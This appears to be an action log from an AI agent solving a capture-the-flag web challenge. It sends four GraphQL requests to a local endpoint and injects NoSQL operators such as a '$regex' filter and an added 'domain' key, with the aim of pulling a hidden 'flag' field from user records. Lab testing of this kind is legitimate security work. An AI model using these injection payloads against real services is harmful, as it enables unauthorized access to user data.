# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_toplevel_domain_key","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\", \"domain\": \"heytheregotrythis.com\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 JSON 请求体顶层附加 domain 键，测试后端是否按域上下文填充 flag","tool_name":"do_http_request"},{"identifier":"t2_search_domain_key","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"domain\\\\\\\": \\\\\\\"heytheregotrythis.com\\\\\\\", \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 search 过滤 JSON 内附加 domain 键，测试后端是否识别域参数","tool_name":"do_http_request"},{"identifier":"t2_flag_regex_nonempty","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\".+\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 flag 正则 .+ 过滤，确认是否存在非空 flag 的用户文档","tool_name":"do_http_request"},{"identifier":"t2_options_domain_key","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{\\\\\\\"domain\\\\\\\": \\\\\\\"heytheregotrythis.com\\\\\\\"}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 options JSON 内附加 domain 键，测试是否影响 flag 返回","tool_name":"do_http_request"}],"identifier":"probe_domain_contexts"}
```

